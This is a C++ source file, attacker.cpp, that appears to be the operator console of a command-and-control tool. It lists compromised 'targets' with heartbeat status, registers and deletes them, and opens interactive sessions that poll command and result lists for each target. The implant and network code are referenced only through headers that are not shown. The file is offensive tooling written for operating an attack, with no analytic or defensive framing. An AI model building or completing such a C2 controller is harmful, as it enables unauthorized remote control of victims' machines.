// attacker.cpp — multi-target management console
// Compile: see ../build.txt

#define NOMINMAX
#include "targets.h"
#include "session.h"

#include <windows.h>
#include <string>
#include <iostream>
#include <thread>
#include <chrono>
#include <vector>
#include <limits>

int main(int argc, char* argv[]) {
    if (argc >= 5 && std::string(argv[1]) == "--interactive") {
        std::string targetKey = argv[2];
        std::string cmdListId = argv[3];
        std::string resListId = argv[4];
        int pollIntervalSecs  = (argc >= 6) ? std::stoi(argv[5]) : 5;
        RunInteractiveSession(targetKey, cmdListId, resListId, pollIntervalSecs);
        return 0;
    }

    while (true) {
        std::cout << "\n--- Available Targets ---\n";

        NewMachineRegistrations();

        std::cout << "Refreshing targets...\n";
        std::this_thread::sleep_for(std::chrono::seconds(10));

        DiscoverExistingTargets();

        if (targets.empty()) {
            std::cout << "[!] No targets found. Exiting...\n";
            exit(1);
        }

        int idx = 1;
        std::vector<std::string> keys;
        for (const auto& pair : targets) {
            const Target& t = pair.second;
            std::cout << "  " << idx << ". " << pair.first
                      << "  [" << t.activeStatus << "] (last: " << t.lastHeartbeat << ")\n";
            keys.push_back(pair.first);
            ++idx;
        }
        std::cout << "  R. Refresh targets\n";
        std::cout << "  D. Delete a target\n";
        std::cout << "  0. Quit\n";
        std::cout << "Select target (1-" << keys.size() << "), R to refresh, D to delete, 0 to quit: ";

        std::string choiceStr;
        std::cin >> choiceStr;

        if (choiceStr == "R" || choiceStr == "r") {
            continue;
        }

        if (choiceStr == "D" || choiceStr == "d") {
            std::cout << "Enter target number to delete (1-" << keys.size() << "): ";
            int delChoice;
            std::cin >> delChoice;
            if (delChoice >= 1 && delChoice <= (int)keys.size()) {
                std::string key = keys[delChoice - 1];
                std::cout << "Delete " << key << "? (yes/no): ";
                std::string confirm;
                std::cin >> confirm;
                if (confirm == "yes") {
                    DeleteTarget(targets[key], key);
                    targets.erase(key);
                    std::cout << "[+] Target deleted.\n";
                }
            }
            std::cin.ignore(std::numeric_limits<std::streamsize>::max(), '\n');
            continue;
        }

        int choice;
        try {
            choice = std::stoi(choiceStr);
        } catch (...) {
            std::cout << "[!] Invalid choice.\n";
            std::cin.clear();
            std::cin.ignore(std::numeric_limits<std::streamsize>::max(), '\n');
            continue;
        }

        if (choice == 0) {
            break;
        }
        if (choice < 1 || choice > (int)keys.size()) {
            std::cout << "[!] Invalid choice.\n";
            std::cin.clear();
            std::cin.ignore(std::numeric_limits<std::streamsize>::max(), '\n');
            continue;
        }

        std::string selectedKey = keys[choice - 1];
        Target& tgt = targets[selectedKey];

        std::string cmdLine = "attacker.exe --interactive \"" + selectedKey + "\" \"" +
                              tgt.cmdListId + "\" \"" + tgt.resListId + "\" " +
                              std::to_string(tgt.pollIntervalSecs);

        std::vector<char> cmdBuffer(cmdLine.begin(), cmdLine.end());
        cmdBuffer.push_back('\0');

        STARTUPINFO si = { sizeof(si) };
        PROCESS_INFORMATION pi;
        if (CreateProcess(NULL, cmdBuffer.data(), NULL, NULL, FALSE,
                          CREATE_NEW_CONSOLE, NULL, NULL, &si, &pi)) {
            CloseHandle(pi.hProcess);
            CloseHandle(pi.hThread);
            std::cout << "[*] Interactive session started in a new window for "
                      << selectedKey << "\n";
        } else {
            std::cout << "[-] Failed to launch interactive session. Error: "
                      << GetLastError() << "\n";
        }

        std::cin.ignore(std::numeric_limits<std::streamsize>::max(), '\n');
    }

    std::cout << "Goodbye.\n";
    return 0;
}
